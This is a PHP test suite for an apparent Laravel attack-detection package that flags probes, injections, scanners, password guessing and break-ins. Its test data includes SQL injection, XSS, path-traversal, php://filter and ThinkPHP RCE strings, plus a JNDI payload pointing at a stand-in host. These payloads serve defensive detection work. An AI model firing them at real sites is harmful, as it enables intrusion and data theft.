<?php

use Bitpixel\TrafficBeacon\Middleware\WatchForAttacks;
use Bitpixel\TrafficBeacon\SecurityReporter;
use Bitpixel\TrafficBeacon\Support\DashboardCheck;
use Bitpixel\TrafficBeacon\Support\DashboardClient;
use Bitpixel\TrafficBeacon\Support\ThreatDetector;
use Bitpixel\TrafficBeacon\TrafficBeaconServiceProvider;
use Illuminate\Auth\Events\Attempting;
use Illuminate\Auth\Events\Failed;
use Illuminate\Auth\Events\Login;
use Illuminate\Auth\Events\PasswordResetLinkSent;
use Illuminate\Auth\Events\Registered;
use Illuminate\Auth\GenericUser;
use Illuminate\Contracts\Http\Kernel;
use Illuminate\Foundation\Auth\User;
use Illuminate\Http\Client\Factory;
use Illuminate\Http\Client\Request as ClientRequest;
use Illuminate\Http\Request;
use Illuminate\Http\Response;
use Illuminate\Routing\Route;
use Illuminate\Support\Facades\Event;
use Illuminate\Support\Facades\Http;

const BROWSER = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/131.0 Safari/537.36';

beforeEach(function () {
    $this->freezeTime();
    SecurityReporter::adminsAre(null);
    Http::fake(['dashboard.test/*' => Http::response(['accepted' => 1], 202)]);
});

/**
 * @param  array<string, string>  $headers
 */
function visitorRequest(string $url, string $ip = '203.0.113.7', array $headers = [], string $method = 'GET'): Request
{
    $request = Request::create($url, $method, server: ['REMOTE_ADDR' => $ip, 'HTTP_USER_AGENT' => BROWSER]);
    $request->headers->add($headers);
    app()->instance('request', $request);

    return $request;
}

/**
 * A request the site has answered, as the middleware sees it.
 *
 * @param  array<string, string>  $headers
 */
function answered(string $url, int $status = 404, string $ip = '203.0.113.7', array $headers = []): void
{
    (new WatchForAttacks(app(SecurityReporter::class)))->terminate(visitorRequest($url, $ip, $headers), new Response(status: $status));
}

function failedSignIn(string $email = 'jane@example.com', string $ip = '203.0.113.7'): void
{
    visitorRequest('https://site.test/login', $ip, method: 'POST');
    $credentials = ['email' => $email, 'password' => 'hunter2'];
    app(SecurityReporter::class)->attempting(new Attempting('web', $credentials, false));
    app(SecurityReporter::class)->signInFailed(new Failed('web', null, $credentials));
}

function successfulSignIn(bool $withPassword = true, string $ip = '203.0.113.7', int $id = 1): void
{
    visitorRequest('https://site.test/login', $ip, method: 'POST');

    if ($withPassword) {
        app(SecurityReporter::class)->attempting(new Attempting('web', [], false));
    }

    app(SecurityReporter::class)->signedIn(new Login('web', new GenericUser(['id' => $id]), false));
}

/**
 * Everything sent to the dashboard's security endpoint, once the rest is flushed.
 *
 * @return list<array<string, mixed>>
 */
function securityEvents(): array
{
    app(SecurityReporter::class)->flush();

    return Http::recorded(fn (ClientRequest $request): bool => str_ends_with($request->url(), '/ingest/security'))
        ->flatMap(fn (array $pair): array => $pair[0]['security'])
        ->all();
}

it('recognises attacks', function (string $url, string $type, string $rule) {
    expect((new ThreatDetector)->detect(visitorRequest($url)))->toBe(['type' => $type, 'rule' => $rule]);
})->with([
    ['https://site.test/.env', 'probe', 'secrets'],
    ['https://site.test/.env.production', 'probe', 'secrets'],
    ['https://site.test/.git/config', 'probe', 'secrets'],
    ['https://site.test/blog/wp-login.php', 'probe', 'wordpress'],
    ['https://site.test/wp-admin/setup-config.php', 'probe', 'wordpress'],
    ['https://site.test/xmlrpc.php', 'probe', 'wordpress'],
    ['https://site.test/phpmyadmin/index.php', 'probe', 'database'],
    ['https://site.test/backup.zip', 'probe', 'database'],
    ['https://site.test/dump.sql.gz', 'probe', 'database'],
    ['https://site.test/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', 'probe', 'shell'],
    ['https://site.test/_ignition/execute-solution', 'probe', 'shell'],
    ['https://site.test/actuator/env', 'probe', 'server'],
    ["https://site.test/posts?id=1'+OR+'1'='1", 'injection', 'sql'],
    ['https://site.test/posts?id=1+or+1=1', 'injection', 'sql'],
    ['https://site.test/posts?id=1%20UNION%20ALL%20SELECT%20NULL,NULL', 'injection', 'sql'],
    ['https://site.test/posts?id=1+union/**/select+password+from+users', 'injection', 'sql'],
    ['https://site.test/posts?id=1+AND+SLEEP(5)', 'injection', 'sql'],
    ['https://site.test/search?q=%3Cscript%3Ealert(1)%3C/script%3E', 'injection', 'script'],
    ['https://site.test/search?q=%253Cscript%253Ealert(1)', 'injection', 'script'],
    ['https://site.test/search?q=%3Cimg+src=x+onerror=alert(1)%3E', 'injection', 'script'],
    ['https://site.test/download?file=../../../../etc/passwd', 'injection', 'traversal'],
    ['https://site.test/download?file=..%252F..%252Fconfig', 'injection', 'traversal'],
    ['https://site.test/?x=php://filter/convert.base64-encode/resource=index', 'injection', 'code'],
    ['https://site.test/?s=/index/think/app/invokefunction', 'injection', 'code'],
    ['https://site.test/?x=${jndi:ldap://evil.test/a}', 'injection', 'jndi'],
]);

it('leaves ordinary visits alone', function (string $url) {
    expect((new ThreatDetector)->detect(visitorRequest($url)))->toBeNull();
})->with([
    'https://site.test/',
    'https://site.test/posts/how-to-select-a-union-representative',
    'https://site.test/search?q=select+committee+on+the+european+union',
    'https://site.test/search?q=trade+union+select+committee',
    'https://site.test/search?q="black"+and+size=10',
    'https://site.test/search?q=o\'brien+and+sons',
    'https://site.test/search?q=rock+and+roll+or+jazz',
    'https://site.test/search?q=how+to+sleep+better',
    'https://site.test/search?q=price+<+100+and+>+50',
    'https://site.test/login?redirect=/account/../billing',
    'https://site.test/login?next=https://site.test/posts?id=1',
    'https://site.test/.well-known/security.txt',
    'https://site.test/wp-content/uploads/2014/05/photo.jpg',
    'https://site.test/about.php',
    'https://site.test/contact/index.php',
    'https://site.test/environment',
    'https://site.test/vendor/telescope/app.css',
    'https://site.test/telescope/requests',
    'https://site.test/articles/javascript-basics',
]);

it('recognises attack tools by the name they give', function (string $userAgent, string $rule) {
    expect((new ThreatDetector)->detect(visitorRequest('https://site.test/', headers: ['User-Agent' => $userAgent])))->toBe(['type' => 'tool', 'rule' => $rule]);
})->with([
    ['sqlmap/1.8#stable (https://sqlmap.org)', 'sqlmap'],
    ['Mozilla/5.0 (Nikto/2.5.0)', 'nikto'],
    ['Fuzz Faster U Fool v2.1.0', 'ffuf'],
]);

it('does not call a page the site really has a probe, but looks past a catch-all route', function (string $uri, bool $isProbe) {
    $request = visitorRequest('https://site.test/phpmyadmin/');
    $request->setRouteResolver(fn (): Route => (new Route('GET', $uri, []))->bind($request));

    expect((new ThreatDetector)->detect($request) !== null)->toBe($isProbe);
})->with([['phpmyadmin', false], ['{any}', true]]);

it('sends an attack without the query string, and the same one many times as one with a count', function () {
    foreach (range(1, 30) as $try) {
        answered("https://site.test/search?q=<script>secret{$try}</script>&email=jane@example.com", 200);
    }

    $events = securityEvents();

    expect(array_sum(array_column($events, 'hits')))->toBe(30)
        ->and(count($events))->toBeLessThanOrEqual(2)
        ->and($events[0])->toMatchArray(['type' => 'injection', 'rule' => 'script', 'ip' => '203.0.113.7', 'country' => null, 'method' => 'GET', 'path' => '/search', 'status' => 200])
        ->and(json_encode($events))->not->toContain('secret')->not->toContain('jane');
});

it('reports scanning only once a visitor has opened many pages that do not exist', function () {
    foreach (range(1, 19) as $page) {
        answered("https://site.test/missing-{$page}");
    }
    expect(securityEvents())->toBe([]);

    answered('https://site.test/missing-20');

    expect(securityEvents())->toHaveCount(1)
        ->and(securityEvents()[0])->toMatchArray(['type' => 'scan', 'rule' => 'not_found', 'hits' => 20, 'status' => 404]);
});

it('does not count missing images, broken links on the site or search engines as scanning', function (array $headers) {
    foreach (range(1, 40) as $page) {
        answered("https://site.test/missing-{$page}", headers: $headers);
    }

    expect(securityEvents())->toBe([]);
})->with([
    'image' => [['Sec-Fetch-Dest' => 'image']],
    'own link' => [['Referer' => 'https://site.test/blog']],
    'search engine' => [['User-Agent' => 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)']],
]);

it('forgets missing pages after the time they are counted over', function () {
    foreach (range(1, 19) as $page) {
        answered("https://site.test/missing-{$page}");
    }
    $this->travel(6)->minutes();
    answered('https://site.test/missing-20');

    expect(securityEvents())->toBe([]);
});

it('keeps a few failed sign-ins to itself and reports many, never saying which account', function () {
    foreach (range(1, 9) as $try) {
        failedSignIn();
    }
    expect(securityEvents())->toBe([]);

    failedSignIn();

    expect(securityEvents())->toHaveCount(1)
        ->and(securityEvents()[0])->toMatchArray(['type' => 'password_guessing', 'rule' => 'one_ip', 'hits' => 10, 'method' => 'POST', 'path' => '/login'])
        ->and(json_encode(securityEvents()))->not->toContain('jane')->not->toContain('hunter2');
});

it('notices one account being tried from many addresses', function () {
    foreach (range(1, 10) as $host) {
        failedSignIn('Jane@example.com', "203.0.113.{$host}");
    }

    expect(array_column(securityEvents(), 'rule'))->toBe(['one_account']);
});

it('counts one address guessing at one account only once, even after the owner mistyped', function () {
    foreach (range(1, 3) as $try) {
        failedSignIn(ip: '198.51.100.4');
    }
    foreach (range(1, 10) as $try) {
        failedSignIn();
    }

    expect(array_column(securityEvents(), 'rule'))->toBe(['one_ip']);
});

it('reports a sign-in that works after many that did not', function () {
    foreach (range(1, 10) as $try) {
        failedSignIn("user{$try}@example.com");
    }
    successfulSignIn();
    successfulSignIn();

    expect(array_column(securityEvents(), 'type'))->toBe(['password_guessing', 'break_in']);
});

it('does not take these sign-ins for a break-in', function (int $failures, bool $withPassword, string $ip) {
    foreach (range(1, $failures) as $try) {
        failedSignIn("user{$try}@example.com");
    }
    successfulSignIn($withPassword, $ip);

    expect(array_column(securityEvents(), 'type'))->not->toContain('break_in');
})->with([
    'after a few mistakes' => [9, true, '203.0.113.7'],
    'by a remember-me cookie' => [10, false, '203.0.113.7'],
    'from another address' => [10, true, '198.51.100.4'],
]);

it('takes the country from Cloudflare only when the site is behind it', function (?string $header, ?string $country) {
    config()->set('traffic-beacon.ip_header', $header);
    app()->forgetInstance(SecurityReporter::class);

    answered('https://site.test/.env', headers: ['CF-Connecting-IP' => '198.51.100.9', 'CF-IPCountry' => 'NL']);

    expect(securityEvents()[0])->toMatchArray(['country' => $country, 'ip' => $header === null ? '203.0.113.7' : '198.51.100.9']);
})->with([['CF-Connecting-IP', 'NL'], [null, null]]);

it('keeps events for later when the dashboard cannot take them', function () {
    Http::swap(new Factory);
    Http::fake(['dashboard.test/*' => Http::sequence()->push(status: 503)->whenEmpty(Http::response(['accepted' => 1], 202))]);

    answered('https://site.test/.env');
    $client = new DashboardClient(config('traffic-beacon'));
    expect($client->kept())->toBe(1);

    $this->travel(2)->minutes();
    expect($client->resend())->toBe(1)->and($client->kept())->toBe(0);
});

it('watches in a deployed site unless turned off', function (bool $on) {
    config()->set('traffic-beacon.track_security', $on);
    app()->forgetInstance(SecurityReporter::class);
    app()->instance('env', 'production');
    (new TrafficBeaconServiceProvider(app()))->boot();

    expect(app(Kernel::class)->hasMiddleware(WatchForAttacks::class))->toBe($on)
        ->and(Event::hasListeners(Failed::class))->toBe($on);
})->with([true, false]);

/**
 * The request a visitor makes, matched to a route.
 */
function routedRequest(string $url, string $uri, string $method = 'GET', ?string $name = null): Request
{
    $request = visitorRequest($url, method: $method);
    $route = (new Route($method, $uri, ['as' => $name]))->bind($request);
    $request->setRouteResolver(fn (): Route => $route);

    return $request;
}

function refused(string $url, string $uri, int $status = 403): void
{
    app(SecurityReporter::class)->inspect(routedRequest($url, $uri), new Response(status: $status));
}

it('reports one address signing in to many accounts, each counted once', function () {
    foreach ([...range(1, 9), 9, 9] as $id) {
        successfulSignIn(id: $id);
    }
    foreach (range(20, 40) as $id) {
        successfulSignIn(withPassword: false, id: $id);
    }
    expect(securityEvents())->toBe([]);

    successfulSignIn(id: 10);

    expect(securityEvents())->toHaveCount(1)
        ->and(securityEvents()[0])->toMatchArray(['type' => 'many_accounts', 'rule' => 'one_ip', 'hits' => 10])
        ->and(securityEvents()[0])->not->toHaveKey('account');
});

it('reports many different numbered records being refused', function (int $status) {
    foreach ([...range(1, 19), 19, 19] as $id) {
        refused("https://site.test/orders/{$id}", 'orders/{order}', $status);
    }
    expect(securityEvents())->toBe([]);

    refused('https://site.test/orders/20', 'orders/{order}', $status);

    expect(securityEvents())->toHaveCount(1)
        ->and(securityEvents()[0])->toMatchArray(['type' => 'record_guessing', 'rule' => 'refused', 'hits' => 20, 'status' => $status, 'path' => '/orders/20']);
})->with([403, 404]);

it('does not take refused pages without a number for guessing records', function () {
    foreach (range(1, 40) as $try) {
        refused("https://site.test/posts/title-{$try}", 'posts/{post}');
        refused("https://site.test/orders/{$try}", 'orders/{order}', 200);
    }

    expect(securityEvents())->toBe([]);
});

it('reports a flood of sign-ups, but not accounts made by a command', function () {
    $user = new GenericUser(['id' => 1]);

    foreach (range(1, 30) as $try) {
        visitorRequest('https://site.test');
        app(SecurityReporter::class)->signedUp(new Registered($user));
    }
    expect(securityEvents())->toBe([]);

    foreach (range(1, 10) as $try) {
        routedRequest('https://site.test/register', 'register', 'POST');
        app(SecurityReporter::class)->signedUp(new Registered($user));
    }

    expect(array_column(securityEvents(), 'rule'))->toBe(['sign_ups']);
});

it('counts a password reset once, whether or not the account exists', function () {
    foreach (range(1, 10) as $try) {
        $request = routedRequest('https://site.test/forgot-password', 'forgot-password', 'POST', 'password.email');

        if ($try % 2 === 0) {
            app(SecurityReporter::class)->passwordResetSent(new PasswordResetLinkSent(new User));
        }

        app(SecurityReporter::class)->inspect($request, new Response(status: 302));
        expect(securityEvents())->toHaveCount($try === 10 ? 1 : 0);
    }

    expect(securityEvents()[0])->toMatchArray(['type' => 'form_flood', 'rule' => 'password_resets', 'hits' => 10]);
});

it('reports an admin signing in, with the account scrambled, once the site says who they are', function () {
    successfulSignIn(id: 7);
    expect(securityEvents())->toBe([]);

    SecurityReporter::adminsAre(fn (GenericUser $user): bool => $user->getAuthIdentifier() === 7);
    successfulSignIn(id: 8);
    successfulSignIn(withPassword: false, id: 7);
    $events = securityEvents();

    expect($events)->toHaveCount(1)
        ->and($events[0])->toMatchArray(['type' => 'admin_sign_in', 'rule' => 'signed_in', 'ip' => '203.0.113.7'])
        ->and($events[0]['account'])->toMatch('/^[0-9a-f]{64}$/')
        ->and($events[0]['account'])->not->toBe(hash('sha256', 'web|7'));
});

it('leaves out the dashboard\'s own checks, but nobody else\'s', function (Closure $header, bool $isReported) {
    answered('https://site.test/.env', headers: [DashboardCheck::HEADER => $header()]);

    expect(securityEvents())->toHaveCount($isReported ? 1 : 0);
})->with([
    'signed' => [fn () => now()->getTimestamp().'.'.DashboardCheck::signature(now()->getTimestamp(), '/.env', 'bpx_test'), false],
    'made up' => [fn () => now()->getTimestamp().'.'.str_repeat('a', 64), true],
    'for another address' => [fn () => now()->getTimestamp().'.'.DashboardCheck::signature(now()->getTimestamp(), '/', 'bpx_test'), true],
    'old' => [fn () => (now()->getTimestamp() - 600).'.'.DashboardCheck::signature(now()->getTimestamp() - 600, '/.env', 'bpx_test'), true],
]);

it('still notices a break-in when the site\'s rule for admins fails', function () {
    SecurityReporter::adminsAre(fn (GenericUser $user): bool => throw new RuntimeException('No such column.'));

    foreach (range(1, 10) as $try) {
        failedSignIn("user{$try}@example.com");
    }
    successfulSignIn();

    expect(array_column(securityEvents(), 'type'))->toBe(['password_guessing', 'break_in']);
});
